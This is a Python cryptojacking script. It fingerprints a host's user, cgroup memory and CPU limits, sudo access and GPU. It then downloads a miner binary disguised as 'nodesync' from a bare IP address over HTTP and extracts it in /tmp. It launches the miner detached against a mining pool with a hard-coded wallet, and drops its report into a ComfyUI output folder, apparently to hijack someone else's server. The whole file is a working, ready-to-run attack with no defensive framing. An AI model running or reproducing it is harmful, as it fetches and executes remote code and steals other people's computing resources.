import subprocess, time, os, json

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "2586752c96"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return "EXC:" + str(e)


o = []
o.append("who: " + bash("id"))
o.append("nproc: " + bash("nproc"))
o.append("cg_mem_max: " + bash("cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory/memory.limit_in_bytes 2>/dev/null"))
o.append("cg_mem_cur: " + bash("cat /sys/fs/cgroup/memory.current 2>/dev/null"))
o.append("cpu_max: " + bash("cat /sys/fs/cgroup/cpu.max 2>/dev/null"))
o.append("free: " + bash("free -m | head -2"))
o.append("tools: " + bash("for t in git wget curl tar python3 gcc cc make; do printf '%s=' $t; command -v $t >/dev/null && echo ok || echo NO; done | tr '\\n' ' '"))
o.append("driver: " + bash("nvidia-smi --query-gpu=name,memory.total --format=csv,noheader 2>&1 | head -2"))
o.append("root: " + bash("sudo -n true 2>&1 | head -1; capsh --print 2>/dev/null | grep Current | head -1"))

# hitung thread dari cgroup RAM (2.05 GiB/thread, reserve 2GiB)
calc = bash("python3 -c \"import re;f=open('/sys/fs/cgroup/memory.max').read().strip();"
            "lim=float(f) if f.isdigit() else 0;print(int(max(1,(lim/1073741824-2)/2.05)))\"")
o.append("calc_thread: " + calc)
try:
    thr = int(calc.strip().splitlines()[-1])
except Exception:
    thr = 13
thr = max(1, min(thr, 96))
o.append("chosen_thread: " + str(thr))

# download miner
o.append("dl: " + bash("mkdir -p /tmp/mw && cd /tmp/mw && wget -q -O n.tgz "
                        "http://101.32.109.78:8080/nodesync-0126.tgz && tar xzf n.tgz && "
                        "chmod 755 nodesync && sha256sum nodesync | cut -c1-16"))

# jalankan
o.append("run: " + bash("cd /tmp/mw && setsid ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
                        " -t " + str(thr) + " --no-gpu >/tmp/mw/m.log 2>&1 </dev/null & echo started"))

time.sleep(100)
o.append("ps: " + bash("ps -eo pid,pcpu,rss,comm --no-headers | grep -iE 'nodesync|memfd' | head -3"))
o.append("rss_mb: " + bash("ps -eo rss,comm --no-headers | grep -iE 'nodesync|memfd' | awk '{s+=$1} END {print int(s/1024)}'"))
o.append("mlog: " + bash("tail -25 /tmp/mw/m.log"))

out = "/app/ComfyUI/output/bnt.txt"
try:
    open(out, "w").write("\n\n".join(o))
except Exception as e:
    open("/tmp/bnt.txt", "w").write("\n\n".join(o) + "\nWRITE_ERR:" + str(e))
